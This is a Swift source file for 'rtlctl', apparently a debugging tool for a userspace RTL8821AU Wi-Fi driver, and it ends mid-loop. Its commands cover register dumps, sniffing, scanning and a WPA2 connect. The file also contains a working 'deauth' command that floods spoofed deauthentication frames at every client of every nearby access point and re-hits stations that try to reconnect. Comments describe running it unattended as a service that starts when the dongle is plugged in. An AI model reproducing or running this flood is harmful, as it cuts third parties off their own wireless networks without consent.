// rtlctl: bring-up and debugging tool for the RTL8821AU userspace driver.
import Foundation
import RTL8821AU

func fail(_ msg: String) -> Never {
    FileHandle.standardError.write(Data((msg + "\n").utf8))
    exit(1)
}

func hex(_ b: [UInt8]) -> String { b.map { String(format: "%02x", $0) }.joined(separator: " ") }

func usage() -> Never {
    print("""
    usage: rtlctl <command> [options]
      info                         open the dongle, print descriptors and key registers
      rom                          power on and dump the EFUSE config (MAC address, calibration)
      regs ADDR [LEN]              read LEN bytes (default 4) of chip registers at hex ADDR
      bringup [--fw PATH]          power on the chip and load the 8051 firmware only
      init [--fw PATH]             full init: power, firmware, MAC, DMA, baseband, RF
      sniff --chan N [--secs S] [--raw]   listen on one channel and print management frames
      probe --chan N --ssid NAME [--count N]   transmit directed probe requests, show replies addressed to us
      connect --chan N --ssid NAME [--pings N] [--tunnel]   join a WPA2-PSK network (prompts for the passphrase)
      savekey --ssid NAME            save the derived key once (type the passphrase twice) for later test runs
      speedtest --ssid NAME [--chan N] [--width 20|40|80] [--rates auto,vht3,mcs7,ofdm24]   join with the saved key and measure throughput (no root)
                                   more: --bulk IP[:PORT] (up/down against tools/bulk_server.py), --download, --no-agg, --no-iqk, --verify-agg
      hstest --chan N --ssid NAME    diagnose the WPA2 handshake with a made-up passphrase (no real secret)
      assoc --chan N --ssid NAME     authenticate and associate only (no passphrase needed), then leave
      scan [--band 5|2|all] [--dwell MS] [--rounds N]   sweep channels and list access points
      deauth [--band 2|5|all] [--secs S] [--burst N] [--reason N] [--chans a,b]
      deauth --bssid MAC [--bssid MAC ...] --chan N [--secs S] [--burst N] [--reason N]
                                   knock every client off the access points it finds (or off the given ones)
      daemon [--config PATH] [--fw PATH] [--once]   run the reconnecting Wi-Fi service (root; launchd starts it)
      install [--ssid NAME] [--channel N] [--default-route] [--fw PATH] [--dry-run]   install the service (sudo); networks are added from the menu bar app
      uninstall [--dry-run] [--keep-config]   stop the service and remove its files (sudo)
      status [--dry-run]             show whether the service is installed, running and connected
    options: --fw PATH (default firmware/rtwn-rtl8821aufw.bin)
    """)
    exit(2)
}

let args = Array(CommandLine.arguments.dropFirst())
guard let cmd = args.first else { usage() }

func opt(_ name: String) -> String? {
    guard let i = args.firstIndex(of: name), i + 1 < args.count else { return nil }
    return args[i + 1]
}

// Commands that never touch the dongle run first.
if cmd == "savekey" {
    guard let ssid = opt("--ssid") else { usage() }
    cmdSaveKey(ssid: ssid, keyfile: opt("--keyfile"))
    exit(0)
}

// Background service commands (Supervisor.swift, ServiceInstall.swift). The daemon opens the dongle itself,
// once per connection attempt, so none of these may run after the chip is opened below.
switch cmd {
case "daemon": runDaemonCommand(Array(args.dropFirst()))
case "install": runInstallCommand(Array(args.dropFirst()))
case "uninstall": runUninstallCommand(Array(args.dropFirst()))
case "status": runStatusCommand(Array(args.dropFirst()))
default: break
}

// launchd writes our stdout to a file: line-buffer it there instead of buffering for ever.
setvbuf(stdout, nil, _IOLBF, 0)

let chip: RTL8821AU
do { chip = try RTL8821AU() } catch {
    // For the deauth service a missing dongle is the normal idle state, not a crash: exit 0 so launchd
    // does NOT sit in its throttle backoff, and the USB-attach event starts us instantly on plug-in.
    if cmd == "deauth" { fputs("deauth: dongle not present, exiting until attach\n", stderr); exit(0) }
    fail("FAIL: \(error)")
}
chip.log = { print("  [rtl] \($0)") }

func firmware() -> [UInt8] {
    let path = opt("--fw") ?? "firmware/rtwn-rtl8821aufw.bin"
    guard let d = FileManager.default.contents(atPath: path) else { fail("cannot read firmware at \(path)") }
    return [UInt8](d)
}

func dumpKeyRegs() {
    let regs: [(String, UInt32, Int)] = [
        ("SYS_ISO_CTRL", 0x000, 2), ("SYS_FUNC_EN", 0x002, 2), ("APS_FSMCO", 0x004, 4),
        ("CR", 0x100, 2), ("MCUFWDL", 0x080, 4), ("SYS_CFG", 0x0f0, 4),
    ]
    for (name, addr, n) in regs {
        if let v = try? chip.readBytes(addr, n) { print(String(format: "  %-13@ @0x%04x = %@", name as NSString, addr, hex(v) as NSString)) }
        else { print("  \(name) read failed") }
    }
}

func rateName(_ r: UInt8) -> String {
    let names = ["1M", "2M", "5.5M", "11M", "6M", "9M", "12M", "18M", "24M", "36M", "48M", "54M"]
    if Int(r) < names.count { return names[Int(r)] }
    if r >= 0x2c { return "VHT\(Int(r) - 0x2c)" }
    return "MCS\(Int(r) - 0x0c)"
}

switch cmd {
case "info":
    if let d = chip.usb.deviceDescriptor {
        print(String(format: "device: USB %x.%02x vid=%04x pid=%04x bcdDevice=%04x", d.bcdUSB >> 8, d.bcdUSB & 0xff, d.idVendor, d.idProduct, d.bcdDevice))
    }
    let bytes = chip.usb.configurationDescriptorBytes()
    var i = 0
    while i + 2 <= bytes.count {
        let len = Int(bytes[i]), type = bytes[i + 1]
        if len < 2 || i + len > bytes.count { break }
        if type == 0x05, len >= 7 {
            let a = bytes[i + 2]
            print(String(format: "  endpoint 0x%02x %@ %@", a, (a & 0x80 != 0 ? "IN " : "OUT") as NSString, ["control", "isoch", "bulk", "interrupt"][Int(bytes[i + 3] & 3)] as NSString))
        }
        i += len
    }
    dumpKeyRegs()

case "regs":
    guard args.count >= 2, let addr = UInt32(args[1].replacingOccurrences(of: "0x", with: ""), radix: 16) else { usage() }
    let n = args.count >= 3 ? Int(args[2]) ?? 4 : 4
    do { print(hex(try chip.readBytes(addr, n))) } catch { fail("FAIL: \(error)") }

case "rom":
    do {
        try chip.powerOn()
        let rom = try chip.readROM()
        print("MAC address     : \(rom.macAddressString)")
        print("crystal cap     : 0x\(String(rom.crystalCapValue, radix: 16))")
        print("thermal meter   : 0x\(String(rom.thermalMeter, radix: 16))")
        print("channel plan    : 0x\(String(rom.channelPlan, radix: 16))")
        print("rfe option      : 0x\(String(rom.rfeOption, radix: 16))")
        print("ext PA 2G/5G    : \(rom.extPA2G)/\(rom.extPA5G)   ext LNA 2G/5G: \(rom.extLNA2G)/\(rom.extLNA5G)")
        for row in stride(from: 0, to: rom.raw.count, by: 16) {
            print(String(format: "%03x: ", row) + hex(Array(rom.raw[row..<row + 16])))
        }
    } catch { fail("FAIL: \(error)") }

case "bringup":
    let fw = firmware()
    print("before:"); dumpKeyRegs()
    do {
        try chip.powerOn()
        let info = try chip.loadFirmware(fw)
        print("firmware running" + (info.map { ": \($0)" } ?? ""))
        dumpKeyRegs()
    } catch {
        print("FAIL: \(error)"); dumpKeyRegs(); exit(1)
    }

case "init":
    do {
        try chip.initialize(firmware: firmware())
        print("chip initialised (MAC, DMA, baseband, RF)")
        dumpKeyRegs()
    } catch { fail("FAIL: \(error)") }

case "chan":
    // Debug: tune a channel and dump the registers that channel switching touches.
    guard let ch = args.dropFirst().first.flatMap({ Int($0) }) else { usage() }
    do {
        try chip.initialize(firmware: firmware())
        try chip.setChannel(ch)
        if args.contains("--reband") { chip.forceBandReapply(); try chip.setChannel(ch) }
        func r32(_ a: UInt32) -> String { String(format: "0x%08x", (try? chip.read32(a)) ?? 0xdead) }
        print("RF 0x18        =", String(format: "0x%05x", (try? chip.rfRead(chain: 0, reg: 0x18)) ?? 0xdead))
        for (n, a) in [("FC_AREA 0x860", 0x860), ("RFMOD 0x8ac", 0x8ac), ("ADC_BUF 0x8c4", 0x8c4), ("L1_PEAK 0x848", 0x848), ("OFDMCCK 0x808", 0x808),
                       ("TX_PATH 0x80c", 0x80c), ("CCK_RX 0xa04", 0xa04), ("PINMUX 0xcb0", 0xcb0), ("TXSCALE 0xc1c", 0xc1c), ("CCA_SEC 0x838", 0x838), ("RCR 0x608", 0x608),
                       ("TRXPTCL 0x668", 0x668), ("RRSR 0x440", 0x440)] as [(String, UInt32)] {
            print("\(n.padding(toLength: 14, withPad: " ", startingAt: 0)) = \(r32(a))")
        }
        print("DATA_SEC 0x483 =", String(format: "0x%02x", (try? chip.read8(0x483)) ?? 0xff), " CCK_CHECK 0x454 =", String(format: "0x%02x", (try? chip.read8(0x454)) ?? 0xff))
        // Extra state that could differ between good and bad runs.
        for (n, a) in [("MCUFWDL 0x80", 0x80), ("CR 0x100", 0x100), ("RXDMA_STATUS 0x290", 0x290), ("TRXDMA 0x10c", 0x10c), ("RXFF_BNDY 0x114", 0x114),
                       ("AGC 0xc50", 0xc50), ("RXIGI 0xc54", 0xc54), ("CCA 0x82c", 0x82c), ("BB_ENABLE 0x2", 0x2), ("RF_CTRL 0x1c", 0x1c)] as [(String, UInt32)] {
            print("\(n.padding(toLength: 18, withPad: " ", startingAt: 0)) = \(r32(a))")
        }
        let rx = try chip.openRX()
        let t0 = Date(); var frames = 0, bytes0 = 0
        while Date().timeIntervalSince(t0) < 2 { frames += (try rx.poll(timeout: 0.1)).count }
        bytes0 = rx.bytesRead
        print("RESULT: \(frames) frames, \(bytes0) bytes in 2 s")
        if args.contains("--diff") {
            // Snapshot baseband (0x800-0xfff) and RF (0x00-0xff) registers, hop to 2.4 GHz and back, snapshot again, print differences.
            func snap() -> ([UInt32: UInt32], [UInt32: UInt32]) {
                var bb: [UInt32: UInt32] = [:], rf: [UInt32: UInt32] = [:]
                for a in stride(from: UInt32(0x800), to: 0x1000, by: 4) { bb[a] = (try? chip.read32(a)) ?? 0xdead }
                for r in UInt32(0)..<0x100 { rf[r] = (try? chip.rfRead(chain: 0, reg: r)) ?? 0xdead }
                return (bb, rf)
            }
            let before = snap()
            for c in [11, ch] { try chip.setChannel(c); usleep(150_000) }
            let after = snap()
            var n = 0
            for a in before.0.keys.sorted() where before.0[a] != after.0[a] && n < 60 {
                print(String(format: "BB 0x%03x: %08x -> %08x", a, before.0[a]!, after.0[a]!)); n += 1
            }
            for r in before.1.keys.sorted() where before.1[r] != after.1[r] && n < 90 {
                print(String(format: "RF 0x%02x: %05x -> %05x", r, before.1[r]!, after.1[r]!)); n += 1
            }
            print("diff entries printed: \(n)")
        }
        if args.contains("--retune") {
            // Does retuning rescue a deaf start?
            for (label, hop) in [("hop to 36 and back", [36, ch]), ("hop to 11 and back", [11, ch])] {
                for c in hop { try chip.setChannel(c); usleep(150_000) }
                rx.flush()
                var f2 = 0; let t1 = Date()
                while Date().timeIntervalSince(t1) < 2 { f2 += (try rx.poll(timeout: 0.1)).count }
                print("AFTER \(label): \(f2) frames in 2 s")
            }
        }
    } catch { fail("FAIL: \(error)") }

case "sniff":
    guard let ch = opt("--chan").flatMap({ Int($0) }) else { usage() }
    let secs = opt("--secs").flatMap { Double($0) } ?? 5
    let raw = args.contains("--raw")
    do {
        try chip.initialize(firmware: firmware())
        if let pre = opt("--pre").flatMap({ Int($0) }) { try chip.setChannel(pre); print("pre-tuned to channel \(pre)") }
        try chip.setChannel(ch)
        if args.contains("--twice") { try chip.setChannel(ch) }
        if let ms = opt("--settle").flatMap({ UInt32($0) }) { usleep(ms * 1000) }
        print("listening on channel \(ch) for \(secs)s ...")
        let rx = try chip.openRX()
        if args.contains("--trace") { rx.trace = { print("    \($0)") } }
        var seen: [String: (BeaconInfo, Int, Int)] = [:]   // bssid -> info, count, best rssi
        var total = 0, bad = 0
        let deadline = Date().addingTimeInterval(secs)
        let t0 = Date(); var lastPulse = 0
        while Date() < deadline {
            if args.contains("--pulse"), Int(Date().timeIntervalSince(t0)) > lastPulse {
                lastPulse = Int(Date().timeIntervalSince(t0)); print("  t=\(lastPulse)s frames=\(total) bytes=\(rx.bytesRead)")
            }
            for f in try rx.poll(timeout: 0.1) {
                total += 1
                if f.crcError { bad += 1; continue }
                if raw { print("  frame \(f.frame.count)B rate=\(rateName(f.rateIndex)) rssi=\(f.rssi) \(hex(Array(f.frame.prefix(24))))") }
                if let b = Dot11.parseBeacon(f.frame) {
                    if args.contains("--rsn") && b.rsn { print("  RSN \(b.bssidString) \"\(b.ssid)\": \(b.rsnDescription) (\(b.rsnIE.count) bytes)") }
                    let key = b.bssidString
                    let prev = seen[key]
                    seen[key] = (b, (prev?.1 ?? 0) + 1, max(prev?.2 ?? -200, f.rssi))
                }
            }
        }
        print("received \(total) frames (\(bad) with errors), \(rx.bytesRead) bytes over USB")
        for (_, v) in seen.sorted(by: { $0.value.2 > $1.value.2 }) {
            print(String(format: "  %@  ch %@  %4d dBm  %@  %@ x%d", v.0.bssidString, "\(v.0.channel ?? ch)", v.2,
                         v.0.security.padding(toLength: 14, withPad: " ", startingAt: 0), "\"\(v.0.ssid)\"", v.1))
        }
    } catch { fail("FAIL: \(error)") }

case "probe":
    guard let ch = opt("--chan").flatMap({ Int($0) }), let ssid = opt("--ssid") else { usage() }
    let count = opt("--count").flatMap { Int($0) } ?? 5
    do {
        let board = try chip.initialize(firmware: firmware())
        try chip.setChannel(ch)
        try chip.enableTX()
        let rx = try chip.openRX()
        let me = board.macAddress
        print("our MAC \(me.map { String(format: "%02x", $0) }.joined(separator: ":")), channel \(ch), probing for \"\(ssid)\"")
        var replies = 0
        for n in 1...count {
            // --queue data sends the frame through the data endpoint (0x08) instead of the management one (0x05)
            let q: TxQueue = opt("--queue") == "data" ? .data(tid: 0) : .management
            try chip.transmit(frame: Frames.probeRequest(src: me, ssid: Array(ssid.utf8)), rate: Rate.ofdm6, queue: q)
            let end = Date().addingTimeInterval(0.4)
            while Date() < end {
                for f in try rx.poll(timeout: 0.05) where !f.crcError && f.frame.count >= 24 {
                    // Only frames addressed to us (unicast to our MAC).
                    guard Array(f.frame[4..<10]) == me else { continue }
                    let subtype = f.frame[0] >> 4, type = (f.frame[0] >> 2) & 3
                    if let b = Dot11.parseBeacon(f.frame) {
                        replies += 1
                        print("  probe response from \(b.bssidString) ssid \"\(b.ssid)\" ch \(b.channel ?? 0) \(b.security) rssi \(f.rssi) rate \(rateName(f.rateIndex))")
                    } else {
                        print("  frame to us: type \(type) subtype \(subtype) len \(f.frame.count) rate \(rateName(f.rateIndex))")
                    }
                }
            }
            print("  sent probe request \(n)/\(count)")
        }
        print(replies > 0 ? "TX WORKS: received \(replies) probe response(s) addressed to us" : "no replies received")
    } catch { fail("FAIL: \(error)") }

case "connect":
    guard let ch = opt("--chan").flatMap({ Int($0) }), let ssid = opt("--ssid") else { usage() }
    let pings = opt("--pings").flatMap { Int($0) } ?? 5
    // The passphrase is typed by the user at the terminal, never taken from arguments, the environment or files.
    func ask(_ prompt: String) -> String? {
        var buf = [CChar](repeating: 0, count: 130)
        guard readpassphrase(prompt, &buf, buf.count, 0x02) != nil else { return nil }
        let text = String(cString: buf)
        buf.withUnsafeMutableBytes { memset($0.baseAddress!, 0, $0.count) }
        return text
    }
    guard let first = ask("Wi-Fi passphrase for \(ssid) (input is hidden): ") else {
        fail("This command asks for the Wi-Fi passphrase and needs an interactive terminal. Run it from Terminal.")
    }
    // Typing blind is easy to get wrong, so ask twice and require a match.
    guard let again = ask("Type it again to confirm: "), again == first else { fail("The two entries did not match. Nothing was sent. Run the command again.") }
    let passphrase = first
    print("Got \(passphrase.utf8.count) characters.")
    guard passphrase.utf8.count >= 8, passphrase.utf8.count <= 63 else { fail("A WPA2 passphrase is 8 to 63 characters.") }
    var sta: Station?
    do {
        try chip.initialize(firmware: firmware())
        let station = try Station(chip: chip)
        sta = station
        station.log = { print("  \($0)") }
        let ap = try station.find(ssid: ssid, channel: ch)
        print("found \"\(ap.ssid)\" \(ap.bssidString) on channel \(ch), \(ap.security)")
        guard ap.rsn, ap.akms.contains(2) else { fail("This access point does not offer WPA2-PSK (it offers \(ap.security)).") }
        try station.authenticate()
        try station.associate(ssid: ssid)
        let session = Session(sta: station)
        session.log = { print("  \($0)") }
        try session.handshake(passphrase: passphrase, ssid: ssid)
        print("CONNECTED: WPA2 handshake complete, link is encrypted")
        let lease = try session.dhcp()
        print("DHCP lease: \(lease.address)/\(lease.subnetMask) gateway \(lease.router ?? "none") dns \(lease.dns.joined(separator: ",")) (\(lease.leaseSeconds) s)")
        if let gw = lease.router, pings > 0 {
            var ok = 0
            for n in 1...pings {
                if let rtt = try session.ping(gw, seq: UInt16(n), timeout: 1.5) { ok += 1; print(String(format: "  ping %@ seq %d: %.1f ms", gw, n, rtt * 1000)) }
                else { print("  ping \(gw) seq \(n): timeout") }
            }
            print("gateway ping: \(ok)/\(pings) replies")
            // Reachability beyond the gateway proves routing and NAT work.
            var inet = 0
            for n in 1...3 { if (try session.ping("1.1.1.1", seq: UInt16(100 + n), timeout: 2)) != nil { inet += 1 } }
            print("internet ping (1.1.1.1 via gateway): \(inet)/3 replies")
        }
        print("frames: sent \(session.stats.txFrames), received \(session.stats.rxFrames), decrypt failures \(session.stats.rxDecryptFail)")
        if args.contains("--tunnel") {
            let tun = try Tunnel()
            try tun.configure(address: lease.address, peer: lease.router ?? lease.address, netmask: lease.subnetMask)
            if let gw = lease.router {
                do { try tun.addScopedDefaultRoute(gateway: gw) }
                catch { print("  note: could not add the interface-scoped route: \(error)") }
            }
            print("interface \(tun.name) is up with \(lease.address). Your normal routes are unchanged.")
            print("Test it with:  curl --interface \(tun.name) https://example.com")
            print("Press Control-C to disconnect.")
            signal(SIGINT, SIG_IGN)
            let sigSource = DispatchSource.makeSignalSource(signal: SIGINT, queue: .main)
            nonisolated(unsafe) var stopRequested = false
            sigSource.setEventHandler { stopRequested = true }
            sigSource.resume()
            try session.runTunnel(tun) { stopRequested }
            if let why = session.linkLost { print("link lost: \(why)") }
        }
        station.disconnect()
        print("disconnected")
    } catch {
        sta?.disconnect()
        fail("FAIL: \(error)")
    }

case "savekey":
    guard let ssid = opt("--ssid") else { usage() }
    cmdSaveKey(ssid: ssid, keyfile: opt("--keyfile"))

case "speedtest":
    guard let ssid = opt("--ssid") else { usage() }
    cmdSpeedTest(chip: chip, ssid: ssid, args: args, firmware: firmware())

case "hstest":
    // Uses a dummy passphrase. The AP still sends handshake message 1, so this shows whether EAPOL
    // frames are received and our replies are heard, without involving the real network secret.
    guard let ch = opt("--chan").flatMap({ Int($0) }), let ssid = opt("--ssid") else { usage() }
    var sta: Station?
    do {
        try chip.initialize(firmware: firmware())
        let station = try Station(chip: chip)
        sta = station
        station.log = { print("  \($0)") }
        _ = try station.find(ssid: ssid, channel: ch)
        try station.authenticate()
        try station.associate(ssid: ssid)
        let session = Session(sta: station)
        session.verbose = true
        session.log = { print("  \($0)") }
        do { try session.handshake(passphrase: "dummy-passphrase-for-diagnostics", ssid: ssid) }
        catch { print("  (expected with a dummy passphrase) \(error)") }
        if let why = session.linkLost { print("  AP action: \(why)") }
        print("  data frames received \(session.stats.rxFrames), sent \(session.stats.txFrames)")
        station.disconnect()
    } catch { sta?.disconnect(); fail("FAIL: \(error)") }

case "assoc":
    guard let ch = opt("--chan").flatMap({ Int($0) }), let ssid = opt("--ssid") else { usage() }
    do {
        try chip.initialize(firmware: firmware())
        let sta = try Station(chip: chip)
        sta.log = { print("  \($0)") }
        let ap = try sta.find(ssid: ssid, channel: ch)
        print("found \"\(ap.ssid)\" \(ap.bssidString) on channel \(ch), \(ap.security), RSN IE \(ap.rsnIE.count) bytes")
        try sta.authenticate()
        try sta.associate(ssid: ssid)
        print("ASSOCIATED with \(ap.bssidString), AID \(sta.aid)")
        // Hold the association briefly, then leave.
        _ = try? sta.waitFor(timeout: 1.0) { _ in Optional<Int>.none }
        sta.disconnect()
    } catch { fail("FAIL: \(error)") }

case "scan":
    let band = opt("--band") ?? "all"
    let dwell = Double(opt("--dwell").flatMap { Int($0) } ?? 250) / 1000
    let rounds = opt("--rounds").flatMap { Int($0) } ?? 2
    var chans: [Int] = []
    if band == "5" || band == "all" { chans += RTL8821AU.channels5GHz }
    if band == "2" || band == "all" { chans += RTL8821AU.channels2GHz }
    if let list = opt("--chans") { chans = list.split(separator: ",").compactMap { Int($0) } }
    do {
        try chip.initialize(firmware: firmware())
        let rx = try chip.openRX()
        var seen: [String: (BeaconInfo, Int, Int)] = [:]
        print("scanning \(chans.count) channels, \(rounds) round(s), \(Int(dwell * 1000)) ms each (receive only) ...")
        for _ in 0..<rounds {
            for ch in chans {
                try chip.setChannel(ch)
                rx.flush()    // drop stale frames from the previous channel
                let end = Date().addingTimeInterval(dwell)
                var chFrames = 0, chBytes0 = rx.bytesRead
                defer { if args.contains("--verbose") { print("  ch \(ch): \(chFrames) frames, \(rx.bytesRead - chBytes0) bytes") } }
                while Date() < end {
                    for f in try rx.poll(timeout: 0.05) where !f.crcError {
                        chFrames += 1
                        if let b = Dot11.parseBeacon(f.frame) {
                            // Trust the channel we are tuned to (adjacent channels can leak in).
                            let key = b.bssidString
                            let prev = seen[key]
                            if prev == nil || f.rssi > prev!.2 { seen[key] = (b, (prev?.1 ?? 0) + 1, f.rssi) }
                            else { seen[key]!.1 += 1 }
                            if b.channel == nil { seen[key]!.0.channel = ch }
                        }
                    }
                }
            }
        }
        print("found \(seen.count) access points:")
        print("  BSSID              CH   RSSI   SECURITY        SSID")
        for (_, v) in seen.sorted(by: { $0.value.2 > $1.value.2 }) {
            print(String(format: "  %@  %3d  %4d   %@  %@", v.0.bssidString, v.0.channel ?? 0, v.2,
                         v.0.security.padding(toLength: 14, withPad: " ", startingAt: 0), v.0.ssid))
        }
    } catch { fail("FAIL: \(error)") }

case "deauth":
    // Deauthentication flood: pretend to be an access point and tell its clients to leave.
    // Stations are learned from the traffic they send, because a deauth addressed to the broadcast address is
    // widely ignored; the frame that works is the one carrying the station's own MAC.
    // Config file: key=value lines, '#' comments. CLI options win over the file.
    //   exclude_ssid = Name1, Name2      exclude_bssid = aa:bb:cc:dd:ee, 11:22:33
    //   band = all | 2 | 5    burst = 8    repeat_secs = 0.12    dwell_ms = 150
    //   gap_ms = 2    reason = 7    discover_every = 3    secs = 0
    struct DeauthConfig {
        var values: [String: [String]] = [:]
        init(path: String) {
            guard let raw = FileManager.default.contents(atPath: path), let text = String(data: raw, encoding: .utf8) else { return }
            for line in text.split(separator: "\n") {
                let s = line.trimmingCharacters(in: .whitespaces)
                if s.isEmpty || s.hasPrefix("#") { continue }
                guard let eq = s.firstIndex(of: "=") else { continue }
                let key = String(s[..<eq]).trimmingCharacters(in: .whitespaces).lowercased()
                let val = String(s[s.index(after: eq)...]).trimmingCharacters(in: .whitespaces)
                values[key, default: []].append(contentsOf: val.split(separator: ",").map { $0.trimmingCharacters(in: .whitespaces) })
            }
        }
        func list(_ k: String) -> [String] { values[k] ?? [] }
        func str(_ k: String) -> String? { values[k]?.last }
    }
    let confPath = opt("--config") ?? "/Library/Application Support/rtl8821au-deauth/deauth.conf"
    let conf = DeauthConfig(path: confPath)
    func settingInt(_ flag: String, _ key: String, _ def: Int) -> Int { opt(flag).flatMap { Int($0) } ?? conf.str(key).flatMap { Int($0) } ?? def }
    func settingDbl(_ flag: String, _ key: String, _ def: Double) -> Double { opt(flag).flatMap { Double($0) } ?? conf.str(key).flatMap { Double($0) } ?? def }
    let reason = UInt16(settingInt("--reason", "reason", 7))
    let burst = settingInt("--burst", "burst", 8)
    let gapMs = UInt32(settingInt("--gap", "gap_ms", 2))
    let dwell = settingDbl("--dwell", "dwell_ms", 150) / 1000
    let secs = settingDbl("--secs", "secs", 0)        // 0 = run until interrupted
    let repeatMs = UInt32(settingDbl("--repeat", "repeat_secs", 0.12) * 1000)
    func parseMAC(_ s: String) -> [UInt8]? {
        let parts = s.split(separator: ":")
        guard parts.count == 6 else { return nil }
        var out: [UInt8] = []
        for p in parts { guard let v = UInt8(p, radix: 16) else { return nil }; out.append(v) }
        return out
    }
    func isMulticast(_ m: [UInt8]) -> Bool { !m.isEmpty && m[0] & 1 != 0 }
    var fixed: [[UInt8]] = []
    var i = 0
    while i < args.count {
        if args[i] == "--bssid", i + 1 < args.count {
            guard let m = parseMAC(args[i + 1]) else { fail("--bssid needs a MAC like aa:bb:cc:dd:ee:ff") }
            fixed.append(m)
            i += 2
        } else { i += 1 }
    }
    // Exclusions: access points whose BSSID starts with one of these prefixes, or whose SSID matches, are never
    // attacked. From --exclude-* options plus the config file.
    var excludedPrefixes: [[UInt8]] = []
    var excludedSsids: [String] = conf.list("exclude_ssid")
    func addExcludeBssid(_ raw: String) {
        let parts = raw.split(separator: ":")
        guard parts.count >= 1, parts.count <= 6, parts.allSatisfy({ UInt8($0, radix: 16) != nil }) else {
            fail("exclude bssid needs a MAC or a prefix like aa:bb:cc:dd:ee, got \"\(raw)\"")
        }
        excludedPrefixes.append(parts.map { UInt8($0, radix: 16)! })
    }
    i = 0
    while i < args.count {
        if args[i] == "--exclude-bssid", i + 1 < args.count { addExcludeBssid(args[i + 1]); i += 2 }
        else if args[i] == "--exclude-ssid", i + 1 < args.count { excludedSsids.append(args[i + 1]); i += 2 }
        else { i += 1 }
    }
    for p in conf.list("exclude_bssid") { addExcludeBssid(p) }
    func isExcluded(bssid: [UInt8], ssid: String) -> Bool {
        for p in excludedPrefixes where bssid.count >= p.count && Array(bssid.prefix(p.count)) == p { return true }
        return !ssid.isEmpty && excludedSsids.contains(ssid)
    }
    let fixedChan = opt("--chan").flatMap { Int($0) }
    if !fixed.isEmpty && fixedChan == nil { fail("--bssid also needs --chan N (the channel that access point is on)") }
    var chans: [Int] = [fixedChan].compactMap { $0 }
    if chans.isEmpty, let list = opt("--chans") ?? conf.str("chans") {
        chans = list.split(separator: ",").compactMap { Int($0) }
    }
    if chans.isEmpty {
        let band = opt("--band") ?? conf.str("band") ?? "all"
        // 2.4 GHz first: most nearby access points live there, so the first attacks land seconds earlier.
        if band == "2" || band == "all" { chans += RTL8821AU.channels2GHz }
        if band == "5" || band == "all" { chans += RTL8821AU.channels5GHz }
    }
    let chansInRange = chans.filter { $0 >= 1 && $0 <= 165 }
    guard !chansInRange.isEmpty else { fail("no valid channel to work on") }
    do {
        try chip.initialize(firmware: firmware())
        try chip.enableTX()
        let rx = try chip.openRX()
        let deadline = secs > 0 ? Date().addingTimeInterval(secs) : Date.distantFuture
        var ssidOf: [String: String] = [:]
        var knownClients: Set<String> = []
        func macString(_ m: [UInt8]) -> String { m.map { String(format: "%02x", $0) }.joined(separator: ":") }
        print("deauthing \(fixed.isEmpty ? "every access point found on \(chansInRange.count) channel(s)" : "\(fixed.count) given access point(s) on channel \(chansInRange[0])")"
              + ", reason \(reason), \(burst) frame(s) per station, \(secs > 0 ? "for \(Int(secs))s" : "until ^C")")
        var sent = 0, cycle = 0, sentThisCycle = 0
        var reconnBlocked = 0, reconnThisCycle = 0          // stations seen re-authenticating right after a hit
        var prevSeen = Set<String>()                        // stations heard last cycle, to count drop-outs
        var lastFollow = [String: Date]()                   // per-station rate limit for follow-up frames
        /// Deauthenticate one station and the whole cell behind one access point.
        // Access points and stations stay cached so that later cycles can hit them again in well under a second;
        // a full sweep is slow (one dwell per channel) and only runs to find new ones.
        var cachedAPs: [String: (mac: [UInt8], ch: Int)] = [:]
        var cachedClients: [String: Set<String>] = [:]
        let discoverEvery = settingInt("--discover", "discover_every", 3)

        /// Watch one received frame: when a station we attacked starts re-authenticating, follow it up at once.
        func watch(_ fr: [UInt8], seen: inout Set<String>) {
            guard fr.count >= 24, fr[0] & 0x3 == 0 else { return }
            let subtype = fr[0] >> 4
            let a1 = Array(fr[4..<10]), a2 = Array(fr[10..<16]), a3 = Array(fr[16..<22])
            for (_, ap) in cachedAPs where !isExcluded(bssid: ap.mac, ssid: ssidOf[macString(ap.mac)] ?? "") {
                guard (a1 == ap.mac || a3 == ap.mac), a2 != ap.mac, !isMulticast(a2) else { continue }
                seen.insert(macString(a2))
                guard subtype == 0 || subtype == 1 else { continue }   // Authentication / Association Request
                let src = macString(a2)
                if let last = lastFollow[src], Date().timeIntervalSince(last) < 0.4 { continue }
                lastFollow[src] = Date()
                reconnBlocked += 1; reconnThisCycle += 1
                let frame = Frames.deauthentication(to: a2, src: ap.mac, reason: reason)
                for _ in 0..<2 { try? chip.transmit(frame: frame); sent += 1; sentThisCycle += 1 }
            }
        }
        func hit(key: String, ap: [UInt8]) throws {
            for c in cachedClients[key] ?? [] {
                guard let dst = parseMAC(c) else { continue }
                let frame = Frames.deauthentication(to: dst, src: ap, reason: reason)
                for _ in 0..<burst {
                    try chip.transmit(frame: frame)
                    sent += 1; sentThisCycle += 1
                    if gapMs > 0 { usleep(gapMs * 1000) }
                }
            }
            let broadcast = Frames.broadcastDeauthentication(bssid: ap, reason: reason)
            for _ in 0..<burst {
                try chip.transmit(frame: broadcast)
                sent += 1; sentThisCycle += 1
                if gapMs > 0 { usleep(gapMs * 1000) }
            }
        }

        func note(_ fr: [UInt8], aps: [String: (mac: [UInt8], ch: Int)]) {
            guard fr.count >= 24, !aps.isEmpty else { return }
            let a1 = Array(fr[4..<10]), a2 = Array(fr[10..<16]), a3 = Array(fr[16..<22])
            for (key, ap) in aps {
                if (a1 == ap.mac || a3 == ap.mac) && a2 != ap.mac && !isMulticast(a2) {
                    cachedClients[key, default: []].insert(macString(a2)); knownClients.insert(macString(a2))
                }
                if a2 == ap.mac && a1 != ap.mac && !isMulticast(a1) {
                    cachedClients[key, default: []].insert(macString(a1)); knownClients.insert(macString(a1))
                }
            }
        }
        while Date() < deadline {
            cycle += 1
            var seenNow = Set<String>()
            if fixed.isEmpty && (cachedAPs.isEmpty || cycle % max(1, discoverEvery) == 1) {
                // Discovery sweep: learn access points and the stations talking through them.
                for ch in chansInRange {
                    if Date() >= deadline { break }
                    try chip.setChannel(ch)
                    rx.flush()
                    var heard: [String: (mac: [UInt8], ch: Int)] = [:]
                    var heardFrames: [[UInt8]] = []
                    let end = Date().addingTimeInterval(dwell)
                    while Date() < end {
                        for f in try rx.poll(timeout: 0.03) where !f.crcError {
                            if let b = Dot11.parseBeacon(f.frame) {
                                heard[b.bssidString] = (b.bssid, ch)     // trust the channel we are tuned to
                                if !b.ssid.isEmpty { ssidOf[b.bssidString] = b.ssid }
                            }
                            heardFrames.append(f.frame)
                            watch(f.frame, seen: &seenNow)
                        }
                    }
                    cachedAPs.merge(heard) { $1 }
